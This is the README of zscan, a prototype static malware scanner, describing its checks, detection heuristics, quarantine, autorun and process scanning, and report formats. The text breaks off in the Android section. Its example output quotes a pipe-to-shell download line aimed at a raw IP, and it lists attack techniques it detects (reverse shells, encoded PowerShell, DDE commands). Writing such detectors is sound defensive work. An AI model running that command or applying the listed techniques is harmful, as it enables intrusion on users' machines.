# zscan

[![CI](https://github.com/michaelsiswantom2-ai/ZScan/actions/workflows/ci.yml/badge.svg)](https://github.com/michaelsiswantom2-ai/ZScan/actions/workflows/ci.yml)

A prototype **static** malware scanner: YARA rule matching plus file heuristics.
It only reads bytes. It never runs or emulates the files it scans, and archives are
opened in memory, never extracted to disk.

## What it checks

| Check | What it looks for |
|---|---|
| Hashes | MD5, SHA-1, SHA-256 of every file |
| Archives | Looks inside zip (incl. docx, jar, apk, whl), tar, gzip, bzip2, xz, Zstandard, 7-Zip, RAR, Windows cabinets (`.cab`) and ISO 9660 disk images (`.iso`, `.img`; a small image holding a shortcut or script is MED, a program LOW, since mailed disk images were the usual way around Windows' "from the internet" warning; UDF-only images are reported as not fully scanned), inside self-extracting 7-Zip, RAR and zip programs, NSIS installers, Windows Installer packages (`.msi`) and Mac installer packages (`.pkg`, with the files they install and their install scripts), inside saved email (see the next row), and inside PyInstaller-frozen Python programs, up to 3 levels deep, in memory. Flags zip bombs (overlapping entries, or compression beyond 1000:1 that would expand to 1 GiB or more; smaller members are simply read), password-protected members (opened and scanned when the message that brought the archive gives the password), member names that exploits use (see "Misleading file names"), links that lead files out of the folder they are unpacked to (see "Links in archives"), and what RAR and tar files hide from their list (see "RAR files" and "Tar files"). An archive takes the verdict of its worst member, shown as `outer.zip!inner/file.exe`. |
| Saved email | Saved messages (`.eml`, Apple Mail's `.emlx`, Outlook's `.msg`), mailboxes (mbox files, such as Thunderbird's folders) and `winmail.dat` are opened like archives: every body (text, HTML, Outlook's compressed RTF) and every attachment is scanned on its own, and forwarded or attached messages are opened in turn (`invoice.eml!Invoice.zip!Invoice.pdf.js`). An attachment that runs code when opened (a script, shortcut, HTA or Help file) is HIGH; a program or installer, a disk image, a OneNote notebook, or a shortcut, connection or settings file (`.url`, `.rdp`, `.reg`...) MED, also inside an attached archive; a web page LOW. A password-protected zip, PDF or Office document sent with its password in the message is opened with that password and scanned, and is MED (see "Saved email" below). |
| PDF files | A PDF's JavaScript, its attached files and anything hidden in or after it are taken out and scanned like files of their own (`report.pdf!javascript.js`, `report.pdf!invoice.exe`). A script that runs by itself when the document opens is LOW; one that carries shellcode, fills memory for an exploit (heap spray), calls a Reader function known from exploits, or saves an attached file and opens it is MED to HIGH. A launch action that starts a program or command is HIGH, attached files are judged like mail attachments, a program hidden in the document's data is HIGH, and a program or archive after its end MED. Keywords disguised with `#xx` escapes are MED. Encrypted documents that open without a password, as most do, are decrypted first, and so are ones that need a password the message carrying them gives (see "PDF files" below). |
| Pictures, sound, video and fonts | Recognised by their content, not their name (40 kinds: PNG, JPEG, GIF, WebP, HEIC, icons, game textures, MP3, WAV, MP4, MOV, MKV, Windows Media, Flash, TrueType, OpenType and more), and followed to where they really end. A program or archive after that end, or a Windows program stored whole inside, is MED; a program written into the file as base64 text (how current malware loaders hide their next stage in a downloaded picture) is HIGH. Each is taken out and scanned like a file of its own (`photo.jpg!after-end-of-file.exe`). Their compression is not taken for packing (see "Pictures, sound, video and fonts" below). |
| Community YARA | `zscan --update` downloads the [YARA-Forge](https://github.com/YARAHQ/yara-forge) rule package (about 5,000 curated rules in `core`) and loads it automatically from then on; when they are more than 30 days old, each scan says so (JSON: `community_rules_age_days`) |
| Bundled YARA | Starter rules in `zscan/rules/` (EICAR, UPX packing for Windows, Linux and Mac files, ransomware recovery-blocking commands, injection API strings in programs and in scripts that call Windows directly, Office auto-exec macros, PHP webshells), or your own with `-r` |
| Threat intel | Offline known-bad hash lists (`--hashlist`, plus the MalwareBazaar list from `--update`). With `--intel`: CIRCL hashlookup (known-good files), MalwareBazaar and VirusTotal. Only hashes are sent, never file contents. |
| Misleading names | A name that says something else than what the file is: `Invoice.pdf.exe`, a real ending pushed out of sight by blanks, a name that reads backwards, a program called `photo.jpg`, a shortcut called `Invoice.pdf` that starts a program (see "Misleading file names" below). |
| Entropy | Whole-file and per-section Shannon entropy (packed or encrypted content). Per section only for code: compressed icons and debug data are random-looking in normal programs too. Not for pictures, sound and video, which are compressed by design, nor for the compressed debug information in Linux programs. Files over 1 MiB are measured on a 1 MiB sample spread through them |
| Signatures (Windows) | Checks with Windows' own WinVerifyTrust, offline, whether a program or a flagged file is validly signed, by its own signature or by one of Windows' catalogs (which sign most of Windows, including its driver files and manifests). On a validly signed file ZScan's general warning signs are listed but not counted; a file changed after it was signed is flagged (see "Windows signatures" below). |
| PE heuristics (Windows) | Packer section names, writable+executable sections (except the start-up section of old drivers), entry point outside or in the last section, missing imports, import combos that suggest injection, keylogging, anti-debugging or privilege tweaks, bad timestamps, overlays (not counting a signature block). Only files whose MZ header points at a PE header count as Windows programs; DOS and 16-bit programs (`.fon` bitmap fonts, the Win16 stubs in SysWOW64) are typed `dos` and left alone |
| ELF heuristics (Linux) | Writable+executable segments, entry point outside the executable segments, missing or out-of-file section table, high-entropy code sections, weak import hints (reverse-shell shape, `ptrace`). Uses a small built-in ELF reader (32/64-bit, both byte orders). |
| Mac programs (Mach-O) | Checks a Mac program's code against its code signature, page by page, so one patched, cracked or infected after it was signed is MED, and so is a library added after signing (how trojanised copies of apps are made). Libraries loaded from temporary, shared or hidden folders, Apple-only entitlements claimed by anyone else, writable+executable memory, an entry point outside the code, packed code, and imports that suggest injecting code into other programs or running it straight from memory. Thin and universal files, 32- and 64-bit, with a small built-in reader. Who signed it is shown but not verified, so a signature never makes a Mac program count as safe (see "Mac programs" below). |
| Mac installers and launch items | Mac installer packages (`.pkg`) are unpacked down to the files they install and the scripts they run as root; Installer JavaScript that runs programs as soon as the package is opened is MED, HIGH when it runs a shell, a download or a decoder, and install scripts that download and run code or run encoded commands are MED. Launch agents and daemons (the property lists that make macOS start a program by itself, XML or binary) are MED when they start a program from a temporary, shared or hidden folder, load a library into the program, or pose as part of macOS, and HIGH when they run a command that downloads or decodes code (see "Mac installer packages and launch items" below). |
| ML check (opt-in, `--ml`) | ELF, PDF and APK files are scored by machine-learning models trained on the public EMBER2024 data: how much does this file look like malware rather than like benign programs? Meant for files no rule knows yet. A statistical hint, never a verdict on its own (see "ML check" below). |
| Office documents | VBA macros in `.doc`, `.xls`, `.ppt` and in the `vbaProject.bin` of `.docm`/`.xlsm` are decompressed (MS-OVBA) and each module's source is scanned like a script (`report.doc!Macros/VBA/Module1`); a macro that runs on opening and downloads, starts programs or calls Windows memory APIs is HIGH. Excel 4.0 (XLM) macro sheets, which VBA checks don't see, are found in every format Excel saves (`.xls` back to Excel 5.0, `.xlsx`, `.xlsm`, `.xlsb` and SYLK): a macro sheet is MED, and a hidden or very hidden one, a name that starts it by itself (`Auto_Open`), or calls such as `EXEC`, `CALL`, `REGISTER` or `URLDownloadToFile` are HIGH. Formulas that run commands through DDE (`=cmd|'/c ...'!A1`) are read in all of those, in CSV and other text files Excel opens, in Excel 2003 XML and in OpenDocument files: a command interpreter is CRIT, another program HIGH, an ordinary data link INFO (see "DDE commands and old macros in Excel files"). OOXML files that fetch a remote template or OLE object when opened (CVE-2017-0199) are HIGH, however the link is written in the package's XML (namespace prefixes, single quotes, character references, UTF-16), and `ms-msdt:`/`mhtml:` links (Follina, CVE-2022-30190) CRIT. RTF files carrying an Equation Editor object (CVE-2017-11882, CVE-2018-0802) are HIGH, objects set to update themselves on opening MED. Files packaged in a document as OLE objects (Word, Excel and PowerPoint, old formats and new, OpenDocument and RTF) are taken out and scanned (`minutes.doc!ObjectPool/_1572084892/invoice.js`): one that runs code when opened is HIGH. Equation Editor data is followed record by record, and an overlong font name (CVE-2017-11882, CVE-2018-0802) or matrix (CVE-2018-0798) is CRIT (see "Embedded objects"). Linked objects are read too: one that loads from a web address or another computer (CVE-2017-0199), or from a local file that runs code, is HIGH, and a SOAP, script or "new" moniker (CVE-2017-8759, CVE-2017-8570) is CRIT (see "Linked objects"). Word fields that run commands through DDE (`DDEAUTO ... cmd.exe "/k ..."`) are read in `.doc`, `.docx`, Word XML and RTF, however they are broken up: a command interpreter is CRIT, another program HIGH (see "DDE commands in Word documents"). Encrypted documents are decrypted and scanned when they open with Excel's built-in password, as exploit documents do to get past filters (MED on a `.docx`/`.xlsx`/`.pptx`, INFO on an `.xls`), or with a password the message carrying them gives; others are listed as not fully scanned (see "Encrypted Office documents"). Needs `olefile` (installed with zscan). |
| OneNote notebooks | Files embedded in `.one` notebooks ([MS-ONESTORE] FileDataStoreObjects) are scanned one by one (`notes.one!embedded-file-2`). A notebook that embeds a program, shortcut or script (HTA, batch, Windows script, PowerShell) is HIGH: that was the main malware wrapper of 2023, behind a "double-click to view" picture. |
| Android apps | An APK's binary manifest (`AndroidManifest.xml`) is read to see what the app will be able to do: an accessibility service together with reading text messages, drawing over other apps, device administrator rights or installing apps is how Android banking trojans work (MED, HIGH when the app also has no icon), and tricks that break analysis tools while Android still installs the app are flagged. The app's code and files are scanned as members (see "Android apps" below). |
| Windows shortcuts | `.lnk` files are parsed ([MS-SHLLINK]): a shortcut whose target is PowerShell, cmd, mshta, wscript, rundll32 and the like with a command line is HIGH (the favourite first stage since Office blocks internet macros), more so when it runs minimised or wears a document icon. A command line padded past the 260 characters Explorer shows (ZDI-CAN-25373) is flagged, and the command line, stored as UTF-16, gets the suspicious-string checks. |
| Running programs (opt-in, `--processes`) | Scans the programs running now and the libraries (DLLs) they have loaded, and flags disguised processes: Windows system program names in the wrong folder or misspelt, programs running from Temp, Downloads or the top of AppData; on Linux programs running from memory only, from deleted files or /tmp, and fake kernel threads (see "Running programs" below). |
| Suspicious strings | Encoded PowerShell and download cradles, shadow-copy deletion, Run-key persistence, reverse shells, pipe-to-shell (stronger when aimed at a raw IP), crypto-miner pool URLs, ransom-note text, raw-IP URLs, .onion addresses, big base64 blobs, and the steps of Mac password stealers (an AppleScript dialog asking for the password, checking it with `dscl -authonly`, reading a browser's key from the keychain), turning off Gatekeeper or removing the download quarantine mark. Everyday mentions (docs, install instructions) are only weak hints, and string hits count one level lower inside compiled binaries and binary data files (databases, caches). Compressed or encrypted content is skipped, because short patterns match random bytes by chance. |

Each finding has a severity (INFO, LOW, MED, HIGH, CRIT). Findings add up to a 0 to 100 score:
any CRIT or a score of 70+ is **malicious**, 15+ is **suspicious**, the rest **clean**. Weak hints
(LOW) only matter when several pile up. Findings that describe the same trait count once, at their
strongest. A packed program (UPX, Themida and the like) shows many signs of packing at once: packer
section names, high-entropy and writable+executable sections, no import table. Together they count
as one MED finding, so packing alone makes a file suspicious, never malicious. Plenty of signed
commercial software is packed. The same goes for the injection API names (the import check and the
bundled YARA rule see the same names, MED at most, and debuggers, overlays and anti-cheat import them
too) and for zip-bomb signs (a game data pack with many extremely compressed members is one trait).

## Install and run

```bash
pip install -e .            # needs yara-python and pefile, Python 3.10+
zscan path/to/file_or_dir   # or: python -m zscan ...
zscan -q -j 0 ~/Downloads   # only show non-clean files, one worker per CPU core
zscan --json dir > report.json
zscan -j 0 --format html -o report.html ~/Downloads   # a page to open in a browser
zscan -j 0 --format sarif -o zscan.sarif .           # for GitHub code scanning and other SARIF tools
zscan --files-from flagged.txt   # scan the paths listed in a file, one per line
zscan --watch ~/Downloads   # keep scanning new downloads as they arrive (Ctrl-C to stop)
zscan -r my_rules/ dir      # use your own YARA rules instead of the bundled ones
zscan --update              # fetch YARA-Forge rules + MalwareBazaar recent hashes
zscan --intel suspicious.exe   # also look the hash up online
pip install -e '.[crypto]'  # optional: the cryptography package, to decrypt PDFs faster
pip install -e '.[ml]'      # optional: numpy + lightgbm for the ML check
zscan --update-ml           # download the EMBER2024 models (about 11 MB)
zscan --ml -q -j 0 ~/Downloads   # also score ELF, PDF and APK files with them
```

Exit codes: `0` clean, `1` suspicious found, `2` malicious found, `3` only errors (unreadable files
or folders, or files that crashed a scan worker), `4` the scan stopped early (scan workers kept
crashing, so only part of the files were scanned; the summary says so), `130` interrupted.

Example (real output):

```
MALICIOUS  score=100  samples/eicar.com
    type=text size=68 entropy=4.872 sha256=275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f
    [CRIT] YARA: EICAR_Test_File  (EICAR antivirus test file (harmless industry test string))
SUSPICIOUS score= 35  samples/invoice.rar
    type=rar size=184 entropy=5.732 sha256=7f682bc752ab54f18fe90b2d7cf96497f85984cd6ec7972771b6ddf08bf0a421
    [HIGH] Decoy name with a program behind a space (WinRAR CVE-2023-38831)  (Invoice.pdf .cmd)
SUSPICIOUS score= 25  samples/setup.sh
    type=script size=54 entropy=4.54 sha256=2c67fe11ad08cce646f010aed281829378b535fa52283cf6a1d061cdd58668ef
    [MED ] Pipe-to-shell download from a raw IP address  (e.g. 'curl -s http://203.0.113.5:8080/x.sh | bash\n')
    [LOW ] Pipe-to-shell download  (e.g. 'curl -s http://203.0.113.5:8080/x.sh | bash\n')
    [LOW ] URL with raw IP address  (e.g. 'http://203.0.113.5:8080/x.sh | bash\n')

Scanned 3 file(s) in 0:00:00: 0 clean, 2 suspicious, 1 malicious, 0 skipped, 0 error
```

### Not fully scanned

A "clean" verdict only covers what zscan could look at. When it could not check something, it
says so in text and JSON (`unscanned`, and `partly_scanned` in the summary) and keeps the verdict
as it is: corrupt archives, the parts of RAR and 7-Zip archives that it cannot unpack (nearly all of a
RAR archive without libarchive), password-protected archive members and encrypted Office documents it could not open, oversized ones, archives nested too deep or with too many members, installers it can't unpack (see "Self-extracting archives and installers"), email attachments that are only a link to a file stored elsewhere, and YARA rules that timed out.
Files over `--max-size` are listed as `skipped`.

### Where a flagged file came from

On Windows, browsers, mail programs and chat apps mark files they save from the internet with a
hidden `Zone.Identifier` stream (the "Mark of the Web"). For every suspicious or malicious file,
ZScan reads it and shows where the file came from, e.g.
`from the internet: https://dl.example.net/invoice.zip  (page https://mail.example.com/)`, and JSON
reports carry it as `origin`. That points at the site or mail to look at next. Nothing is changed,
and clean files aren't looked up.

### Quarantine (`--quarantine`)

```
zscan ~/Downloads --quarantine     # scan, then move every file found malicious into quarantine
zscan --watch ~/Downloads --quarantine   # check new downloads as they arrive; move malicious ones
zscan --quarantine-list            # what is in quarantine, from where, and why
zscan --restore 3f2a9c1b77e0       # put one back exactly where it was (id, or its last 8+ characters)
zscan --restore ID --restore-to ~/x.exe
zscan --quarantine-delete ID       # remove it for good
```

Quarantined files go to `quarantine/` in ZScan's cache folder (`$ZSCAN_HOME`), XOR-scrambled so they
can't be opened or run by accident and other scanners don't keep finding them, each with a JSON note
of its original path, permissions, SHA-256 and the findings that got it moved. Only **malicious**
files are moved, never suspicious ones, and never files in the operating system's own folders
(Windows, Program Files; `/usr`, `/etc`, `/opt` and the like), where moving a wrongly flagged file
could stop the computer from working: those are listed as "NOT moved" for you to decide. A file is
moved only if it still has the content that was scanned, and the original is removed only after the
scrambled copy is safely on disk. A restore checks the SHA-256 and never overwrites an existing file.
An archive with a malicious member is moved as a whole.

### What starts by itself (`--autoruns`)

```bash
zscan --autoruns -q          # list auto-start entries, flag risky ones, scan the files they start
zscan --autoruns -v          # show every entry, not only the risky ones
```

Malware that wants to survive a restart has to register somewhere. zscan reads, without changing
anything:

- Windows: the Run and RunOnce keys (per user and machine, 32- and 64-bit, and the policy Run key),
  both Startup folders, every scheduled task's command and arguments, and services and drivers set
  to start at boot, system start or automatically (`\SystemRoot\...` and `\??\` image paths are
  resolved, so the driver files themselves are scanned and their signatures checked). Also
  start-up values that Windows sets itself and malware changes (Winlogon Shell and Userinit,
  AppInit_DLLs, Command Processor AutoRun, the logon-script value), listed and MED only when they
  differ from Windows' own; Image File Execution Options debuggers (MED: they start instead of the
  named program); PowerShell profiles; and the files in Excel's XLSTART and Word's STARTUP folders,
  which are scanned but not a warning by themselves.
- Browser extensions (Chrome, Chromium, Edge, Brave; every profile, Linux, Mac and Windows): each is
  listed with its manifest. One from outside the browsers' web stores (no store `update_url`) that
  can read every site and use cookies, web requests, scripting, the debugger or a native helper is
  MED: that is how infostealers and ad injectors sideload themselves.
- Linux: `/etc/crontab`, `/etc/cron.d`, user crontabs, systemd services (system and user), XDG
  autostart entries, shell start-up files (bash, zsh, fish, `/etc/profile.d`), the scripts run as
  root at each SSH login (`/etc/update-motd.d`), `RUN+=` commands in local udev rules (run as root
  when a device appears), `command="..."` options on SSH keys (run at each login with that key, for
  you and root) and `/etc/ld.so.preload`.
- Mac: launch agents (yours and `/Library/LaunchAgents`) and launch daemons (`/Library/LaunchDaemons`,
  started as root), with the checks under "Mac installer packages and launch items"; crontabs; login
  and logout hooks; zsh and bash start-up files (yours and `/etc`); and `command="..."` options on
  SSH keys. Apple's own launch items in `/System` are left out (the system volume is sealed and
  checked by macOS), and so are login items, which macOS keeps in a database of its own.

The program each entry starts (for a shell or script host, the script it runs) and the file that
defines the entry are scanned like any other file. Entries whose command line has a first-stage
shape (PowerShell with hidden or encoded commands, script hosts fetching URLs, programs in Temp or
AppData, pipe-to-shell downloads) are listed under "Starts automatically" with their findings, and
a non-empty `/etc/ld.so.preload` (a classic rootkit trick) is MED. A risky entry makes the exit code
at least 1. JSON has an `autoruns` list. A
service or driver started from a folder any user can write to (Temp, AppData, Users\Public,
Downloads, loose files in ProgramData) is HIGH: those run as SYSTEM or in the kernel.

### Running programs (`--processes`)

```bash
zscan --processes -q         # scan the programs running now and the libraries they have loaded
zscan --processes -v         # list every process, not only those with warning signs
```

A file scan finds malware where it is stored; this looks at what is running. zscan lists the
running processes (read-only: nothing is stopped, paused or changed), scans each program file and
each library (DLL, `.so`) they have loaded like any other file, and checks the processes themselves
for disguises:

- Windows: a system program's name (svchost.exe, lsass.exe, csrss.exe, rundll32.exe, explorer.exe
  and 17 other Windows programs) running from anywhere but its own folder in Windows, or as another
  file type, is HIGH, and so is one spelt with Cyrillic or Greek look-alike letters. A name one
  letter away from one of them (scvhost.exe, svchosts.exe, lsas.exe, rundI32.exe) is MED. A program
  running straight from the top of AppData or ProgramData, from the Recycle Bin or from a folder
  inside Windows that any user can write to (Tasks, Tracing, `spool\drivers\color`) is MED; one from
  Temp, Downloads or `C:\Users\Public` is LOW, since installers and updaters do run from there. A
  valid signature makes a folder warning one level weaker, never a name disguise. A DLL loaded from
  one of those folders is LOW.
- Linux: a program running from memory only (memfd, a favourite of fileless malware) is MED, and
  so is one from /dev/shm or from a hidden file in /tmp. A program whose file was deleted after it
  started is LOW (MED in /tmp); one whose file was replaced since, as software updates do, is only
  noted. A user program dressed up as a kernel thread (`[kworker/0:1]`, a crypto-miner trick) is
  HIGH. Deleted and memory-only programs are still scanned, through `/proc/PID/exe`, and programs
  in containers through `/proc/PID/root`.

On Windows the program path comes from Windows' process list, and the DLLs from each process's
module list (PSAPI), never from its memory. The processes that hold sign-in secrets (lsass.exe and
the other core Windows processes) and security products are never opened, since opening them is
what credential-stealing tools do. Without administrator rights, the DLLs of other users' and
system processes can't be listed, but their program files are still scanned. On Linux, without
root only your own processes can be read; the summary counts the rest. Full command lines are never
kept or shown, since they can hold passwords; only a borrowed kernel-thread name is.

The text report ends with "Running now": the processes with warning signs, and which program or
library was flagged. JSON has a `processes` list, and the HTML report a "Running programs with
warning signs" section. A MED or stronger warning sign makes the exit code at least 1. Works on
Windows and Linux; not on macOS yet.

### Weak and quantum-vulnerable keys (`--keys`)

```
zscan --keys                 # look in ~/.ssh and the system's SSH and TLS folders
zscan --keys D:\certs -v     # check every file under a folder, list strong keys too
```

A separate, read-only audit of the RSA, DSA and elliptic-curve keys and certificates on the
machine. It never changes a file's malware verdict, never uses or copies a key, and skips encrypted
private keys. It reads PEM certificates, certificate requests and keys (PKCS#1, PKCS#8, SPKI,
OpenSSL DSA/EC, OpenSSH private keys, whose public half is readable even when encrypted), DER
certificates, and SSH public key lines (`id_*.pub`, `authorized_keys`, `known_hosts`).

- **Broken (HIGH, exit code 2):** RSA keys under 1000 bits (512- and 768-bit keys have been
  factored in public); a modulus with a small factor or an unusable public exponent; primes so close
  that Fermat's method splits the key at once (CVE-2022-26320); the fingerprint of Infineon's flawed
  key generator (ROCA, CVE-2017-15361); and two keys in the same run that share a prime, which
  ZScan finds with a batch GCD over every RSA modulus it read.
- **Weak (MED, exit code 1):** RSA keys under 2048 bits, any DSA key, curves under 224 bits.
- **Not quantum-safe (INFO):** every RSA, DSA, ECDSA, Ed25519 and X25519 key, strong ones too. A
  large quantum computer running Shor's algorithm would break all of them. None exists today, so
  nothing needs to change now, but long-lived keys and data encrypted today ("harvest now, decrypt
  later") are the reason to plan a move to ML-KEM and ML-DSA (FIPS 203 and 204) or hybrid schemes.

What this does **not** do: no program can make an existing RSA or elliptic-curve key safe against a
quantum computer, or against a new factoring method, whether found by people or by AI. What helps is
knowing which keys you have, retiring the weak ones and moving to post-quantum algorithms as your
software (OpenSSH 10 already defaults to the hybrid `mlkem768x25519-sha256` key exchange, and
current browsers use X25519MLKEM768) supports them. ZScan does not check Debian's 2008 weak keys
(CVE-2008-0166, that needs a fingerprint list), keys inside the Windows certificate store or
smart cards, or the TLS settings of servers. Ransomware is caught by the malware scan whatever
cipher it uses; the cipher it brings, post-quantum or not, does not make it more or less detectable.

### Watching a folder (`--watch`)

```bash
zscan --watch ~/Downloads                   # scan each new or changed file, until Ctrl-C
zscan --watch --json -o watch.jsonl ~/Downloads "~/Mail attachments"   # one JSON object per file
```

zscan looks at the folders every `--interval` seconds (default 5) and scans a file once it has
stopped changing for one round, so a download in progress is scanned when it is complete. Files
already there are left alone unless you add `--scan-existing`. Each result is printed with the time;
with `--json` each file is one line of JSON (JSON Lines) with a `scanned_at` time. Ctrl-C stops it
and prints how many files were scanned and flagged; the exit code is then 2 if anything malicious
turned up, 1 if only suspicious, 0 otherwise. It never deletes or moves anything.

It polls rather than hooking into the operating system, so it needs nothing extra and also sees
files arriving over network shares, but each round walks the whole watched folder: use it on
folders where files land, not on a whole drive. It is not real-time protection: a file can be
opened in the seconds before it is scanned.

### Reports (`--format`)

`--format text` (the default) prints one block per file. A file, or a member of an archive, can be
named so that printing the name wipes the warning about it from the screen, adds a line of its own
(`CLEAN ...`), or reads backwards. ZScan shows the characters that do this as escapes (`\x1b`, `\n`,
`\u202e`), in this report, in the HTML page and in everything else it prints. JSON and SARIF keep the
real name, for the program that reads them.

The other formats are meant for `-o FILE`:

- `json` (same as `--json`): every scanned file, clean ones included, with all details.
- `html`: one self-contained page for people. Malicious files first, then suspicious ones, files that
  could not be read and files that were not fully scanned, each with its findings, followed by the
  folders that could not be opened and files that crashed a worker. Clean files are only counted, so a
  whole-drive report stays small. The page loads nothing and runs no script (its Content-Security-Policy
  forbids both), and every file name and matched text in it is escaped, so a file named to look like
  HTML stays plain text.
- `sarif`: [SARIF 2.1.0](https://docs.oasis-open.org/sarif/sarif/v2.1.0/sarif-v2.1.0.html), the format
  code-scanning dashboards read (GitHub's `github/codeql-action/upload-sarif`, VS Code's SARIF viewer).
  One result per finding (LOW and up), levels `error` for HIGH/CRIT, `warning` for MED and `note` for LOW.
  A finding inside an archive points at the archive file, with the member as a logical location.
  Findings left uncounted because of a valid signature are marked as suppressed, and gaps in coverage
  are `zscan/not-fully-scanned` notes. The scan summary is in `invocations[0].properties.summary`.

Like text reports, HTML and SARIF reports written with `-o` are remembered as zscan's own, so the
next scan does not flag them for quoting a finding.

### Parallel scanning (`-j`)

`-j N` runs the analysis in N worker processes (`-j 0` is one per CPU core). Results come out in
the same order and are identical to a single-process scan. Hash lookups and archive roll-ups stay
in the main process, so online lookups keep their rate limits. On 4 cores a scan of `/usr/bin` with
community rules loaded went from 51 s to 16 s.

If a file crashes a worker (a bug in a native library such as YARA or a decompressor can take the
whole process down), zscan scans every file that was in flight again, one at a time, so it finds the
one that does it. That file is reported as an error and listed under "Files that crashed a scan
worker" (`crashed_files` in JSON), and the scan carries on. Only if a fresh worker cannot even scan a
few harmless bytes does zscan stop, with exit code 4 and the summary of what it did scan. This needs
`-j 2` or more: with `-j 1` everything runs in one process, so such a crash ends the scan.

### Speed

Most of the time spent on each file goes into three things: the string checks, counting its bytes
for the entropy, and the YARA rules. Since 0.41 the first two, and the reading of Windows programs,
skip work that never changed a result:

- **String checks:** each runs only on a file that contains one of its words (`vssadmin`, `.onion`,
  `mimikatz`...): looking for a plain word is many times faster than a pattern search through a big
  file. The base64 check marks the base64 letters first and tries its pattern only where 240 or more
  of them are in a row.
- **Entropy:** files over 1 MiB are measured on 4,096 pieces of 256 bytes, placed by the golden ratio.
  Evenly spaced pieces would all land on the same spot of every 4 KiB page of a file built from pages,
  and measured 7.2 where the truth was 0.8. On 822 real files of 1 to 64 MiB the estimate was within
  0.03 of the exact value.
- **Windows programs:** only the import and export tables are read, which is all the checks use. A
  full load also parses the relocations, resources and exception table (a million entries in a big
  DLL), counts every byte of the file once more, and runs a full garbage collection.

On 39,498 files (8.7 GB: this test machine, the PDF and media test sets, and Windows DLLs and
programs from Python packages) a scan took 385 s of processor time instead of 825 s, and 6.0 s
instead of 34.7 s for the 48 Windows programs. Findings, verdicts and scores were the same on every
file that didn't change between the two runs (all but 2); 7 entropy figures moved in the third decimal.

### Scanning a whole computer

```bash
zscan -q -j 0 --progress -o C:\zscan-report.txt C:\       # Windows, one drive at a time
zscan -q -j 0 --progress -o ~/zscan-report.txt /    # Linux (kernel folders are left out)
```

`-o FILE` writes the report as UTF-8, so file names in any language come through, and leaves the
report itself out of the scan. The summary line still appears on screen. `--progress` prints a
line every 30 seconds. To check only what an earlier scan flagged, list those paths in a file, one
per line, and pass it with `--files-from` (UTF-8 or UTF-16, so PowerShell's `>` works; lines
starting with `#` are ignored). On a whole drive zscan also:

- skips Windows cloud-only files (OneDrive "online-only" files and similar) instead of reading
  them, because reading one makes Windows download it. They are counted as skipped, "cloud-only".
- does not follow folder links (symlinks, and directory junctions on Windows), so nothing is
  scanned twice and a link loop cannot trap it.
- lists every folder it could not open, for example system folders that need administrator
  rights, under "Folders that could not be opened" instead of leaving them out quietly. If nothing
  else was found, that makes the exit code 3.
- keeps going when a file name cannot be shown on the console (Thai names on an English Windows
  code page, say): those characters are printed as escapes.
- recognises its own files and copies of them, for example inside a pip-cached wheel, and lists
  them as skipped, "ZScan's own file", under "Skipped as ZScan's own files" (`own_files` in JSON).
  Rule files are full of the very strings they look for, and reports quote what they found, so
  scanning them only raises alarms about ZScan itself. It knows: its own package folder (the code,
  including bytecode for any Python version, its rules and lists; any other kind of file there is
  scanned), the YARA rule files it loaded, the downloaded community rules, every file from its own history that it
  would flag (`zscan/own-history.sha256`, so copies of older versions count too), and every report
  it wrote with `-o` (noted in `reports.sha256` in the cache folder; output redirected with `>` is
  not noted). Matching is by exact content, never by name or folder: an edited copy is scanned like
  any other file. Two of these are taken as they are on disk, so whatever sits under those names in
  the cache folder is trusted: the downloaded rule files (`rules/yara-forge.yar`, `.yarc`, `.json`)
  and the report list. Every file skipped this way is listed, so none of it is hidden.
- sums up cloud-only files by folder, so you can see which sync folder they belong to.
- with `--skip-unchanged`, doesn't read files again that scanned clean last time and have not
  changed since. On this project's test box a repeat scan of `/usr` and `/opt` (149,000 files)
  went from 225 s to 21 s. zscan keeps, in `seen.sqlite` in its cache folder, each clean file's
  size, modification time, file id and, on Linux and macOS, its change time (ctime, which no
  program can set back). Anything flagged, unreadable or not fully scanned is read every time, and
  everything is read again when the rules, hash lists, zscan version or scan options change, or
  after 30 days. It is off with `--intel`, since online answers can change for any file. On Windows
  Python cannot see the change time, so a program that rewrites a file keeping its size and then
  puts its modification time back would go unnoticed until the 30 days are up: run a scan without
  the option now and then.
- leaves out what you ask it to with `--exclude PATTERN` (repeatable). A pattern without a slash
  matches a file or folder name anywhere (`--exclude node_modules --exclude "*.iso"`); one with a
  slash matches the whole path, so start it with `*` to match anywhere (`--exclude "*/build/*"`,
  `--exclude "C:\Games\*"`). Folders that match are not entered at all. Everything left out is
  counted in the summary and listed under "Left out by --exclude" (`excluded` in JSON), because
  malware likes to hide in exactly the folders people exclude.
- on Linux, leaves out the kernel's own file systems (`/proc`, `/sys`, `/dev`, cgroups and the
  like), so `zscan /` works: they hold no stored files, and some never stop (`/proc/kmsg` waits for
  the next kernel message, which used to stall a scan of `/` for good). They are listed under
  "Left out as Linux system folders". Naming one directly (`zscan /proc/1234`) still scans it.
- reads only plain files, without waiting: a FIFO or device that turns up in a file's place is
  reported as "not a regular file" instead of hanging a worker.

### Windows signatures

On Windows, ZScan asks Windows itself (WinVerifyTrust) whether a program or a flagged file is validly signed,
by a signature in the file (programs, installer packages, scripts) or by one of Windows' catalogs,
which sign most of Windows' own files, including driver `.inf` files, setup manifests and
firmware. The check stays offline: no revocation lookups and no downloads of certificates, so nothing
about your files leaves the computer. Certificates that Windows distrusts on its own (its local
list of known stolen certificates) still fail.

- **Validly signed:** ZScan's general warning signs (imports, sections, entropy, strings, and the
  bundled UPX and injection-API rules that mirror them) are still listed, marked "not counted:
  validly signed by ...", but add nothing to the score. These signs describe what plenty of
  legitimate software does: on one Windows PC, 1,310 of 1,796 flagged files were validly signed,
  mostly by Microsoft, and most were flagged only for such signs. Malware rules (YARA-Forge and the
  bundled ones that describe malware), hash lists and the ML check count in full, because signed
  malware exists. The summary says how many signed programs were not flagged because of this.
- **Changed after it was signed** (the file no longer matches its signature): MED. Patched,
  cracked and infected programs look like this.
- **Signed with a certificate Windows distrusts:** HIGH.
- **Signature not valid** for another reason (expired without a timestamp, unknown root): noted,
  and the file counts like an unsigned one.

Every program is checked, so that one changed after it was signed is caught even when nothing
else about it stands out. On one PC, checking all 22,519 installed programs took 26 ms of CPU time
per program on average (Office's biggest files took a few seconds), which adds about 3% to a
whole-drive scan, and found 4 changed after they were signed. Other files are checked only when
something else flags them. Archives and their members are not checked. Use `--no-signatures` to count signed files like unsigned ones. JSON reports carry the result as
`signature` (`status`, `kind`, `signer`, `reason`) for every checked file.

### Android apps (`.apk`)

An APK is a zip file: its code (`classes.dex`), native libraries and assets are scanned as members
